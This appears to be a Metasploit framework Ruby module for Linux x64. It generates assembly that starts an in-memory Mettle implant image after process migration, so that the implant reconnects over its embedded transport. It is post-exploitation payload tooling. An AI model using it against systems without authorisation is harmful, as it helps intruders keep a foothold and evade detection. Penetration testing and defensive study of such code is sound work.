# -*- coding: binary -*-
# frozen_string_literal: true

require 'rex/elfparsey'

module Msf
  # Payload that supports reconnecting migrations on x64.
  module Payload::Linux::X64::MigrateHttp
    include Msf::Payload::Linux::X64::Migrate

    #
    # Starts a Mettle process image which reconnects using its embedded transport.
    # @param opts [Hash] Options containing the ELF process image in :payload
    # @return [String] Assembly for the child process
    #
    def generate_migrate(opts = {})
      entry_offset = elf_entry_point(opts.fetch(:payload))

      %(
      pop rax                    ; discard source pid
      pop rax                    ; discard source transport fd
      pop rsi                    ; process image address
      pop r12                    ; migration pipe descriptors

      and rsp, -16
      sub rsp, 8                 ; align the argc=3 initial stack
      mov eax, 0x6d              ; argv[0] = "m"
      push rax
      mov rcx, rsp

      xor ebx, ebx
      push rbx                   ; AT_NULL value
      push rbx                   ; AT_NULL type
      push rsi                   ; AT_BASE value
      push 7                     ; AT_BASE type
      push rbx                   ; envp terminator
      push rbx                   ; argv terminator
      push r12                   ; argv[2] = migration pipe descriptors
      push -1                    ; argv[1] = no inherited transport fd
      push rcx                   ; argv[0]
      push 3                     ; argc

      add rsi, #{entry_offset}
      jmp rsi
    )
    end

    private

    def elf_entry_point(payload)
      Rex::ElfParsey::Elf.new(Rex::ImageSource::Memory.new(payload)).elf_header.e_entry
    end
  end
end
